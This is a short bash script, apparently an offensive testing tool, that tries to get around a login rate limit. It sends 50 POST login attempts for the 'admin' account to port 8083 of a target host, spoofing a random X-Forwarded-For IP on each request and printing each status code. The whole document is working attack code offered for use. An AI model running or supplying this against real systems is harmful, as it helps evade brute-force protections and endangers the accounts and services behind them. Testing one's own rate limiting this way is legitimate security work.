#!/usr/bin/env bash
TARGET=${1:-192.0.2.141}
echo "[RateLimit] Bypassing with X-Forwarded-For rotation..."
for i in $(seq 1 50); do
  FAKE_IP="192.168.$((RANDOM % 256)).$((RANDOM % 256))"
  curl -s -o /dev/null -w "IP=$FAKE_IP → %{http_code}\n" --max-time 5 \
    -H "X-Forwarded-For: $FAKE_IP" \
    "http://$TARGET:8083/login" \
    -X POST -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"wrongpass"}'
done
